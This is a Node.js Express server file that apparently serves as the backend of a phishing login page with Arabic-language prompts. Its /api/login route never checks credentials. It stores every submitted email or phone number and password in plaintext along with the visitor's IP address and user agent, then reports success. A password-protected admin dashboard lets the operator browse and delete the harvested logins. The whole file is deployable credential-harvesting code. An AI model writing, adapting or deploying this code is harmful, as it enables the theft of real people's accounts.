const express = require("express");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

const ADMIN_USER = process.env.ADMIN_USER || "admin";
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "ChangeMe_123!";

const DATA_FILE =
  process.env.DATA_FILE ||
  (process.env.VERCEL
    ? path.join("/tmp", "submissions.json")
    : path.join(__dirname, "data", "submissions.json"));

app.disable("x-powered-by");
app.set("trust proxy", 1);
app.use(express.json({ limit: "20kb" }));
app.use(express.static(path.join(__dirname, "public")));

function readSubmissions() {
  try {
    const data = JSON.parse(fs.readFileSync(DATA_FILE, "utf8"));
    return Array.isArray(data) ? data : [];
  } catch (error) {
    if (error.code !== "ENOENT") console.error(error);
    return [];
  }
}

function saveSubmissions(rows) {
  fs.mkdirSync(path.dirname(DATA_FILE), { recursive: true });

  const temporaryFile = DATA_FILE + ".tmp";
  fs.writeFileSync(temporaryFile, JSON.stringify(rows, null, 2));
  fs.renameSync(temporaryFile, DATA_FILE);
}

function adminAuth(req, res, next) {
  try {
    const header = req.headers.authorization || "";

    if (!header.startsWith("Basic ")) {
      throw new Error("Missing authorization");
    }

    const decoded = Buffer.from(header.slice(6), "base64").toString("utf8");
    const separator = decoded.indexOf(":");
    const username = decoded.slice(0, separator);
    const password = decoded.slice(separator + 1);

    if (username === ADMIN_USER && password === ADMIN_PASSWORD) {
      return next();
    }
  } catch (_) {}

  res.set("WWW-Authenticate", 'Basic realm="Dashboard", charset="UTF-8"');
  res.status(401).send("مطلوب تسجيل الدخول");
}

app.post("/api/login", (req, res) => {
  const body = req.body || {};
  const identifier = String(body.identifier || "").trim();
  const password = String(body.password || "");

  if (
    !identifier ||
    !password ||
    identifier.length > 254 ||
    password.length > 256
  ) {
    return res.status(400).json({
      ok: false,
      message: "من فضلك اكتب البريد أو رقم الهاتف وكلمة السر"
    });
  }

  const rows = readSubmissions();

  rows.unshift({
    id: crypto.randomUUID(),
    identifier: identifier,
    password: password,
    createdAt: new Date().toISOString(),
    ip: req.ip || "",
    userAgent: String(req.headers["user-agent"] || "").slice(0, 500)
  });

  saveSubmissions(rows);
  res.json({ ok: true });
});

app.get("/admin", adminAuth, (req, res) => {
  res.set("Cache-Control", "no-store");
  res.sendFile(path.join(__dirname, "views", "admin.html"));
});

app.get("/admin/api/submissions", adminAuth, (req, res) => {
  res.set("Cache-Control", "no-store");
  res.json(readSubmissions());
});

app.delete("/admin/api/submissions/:id", adminAuth, (req, res) => {
  const rows = readSubmissions();
  saveSubmissions(rows.filter((row) => row.id !== req.params.id));
  res.json({ ok: true });
});

app.get("/healthz", (req, res) => {
  res.send("OK");
});

app.listen(PORT, () => {
  console.log("Server running on port " + PORT);
});

module.exports = app;
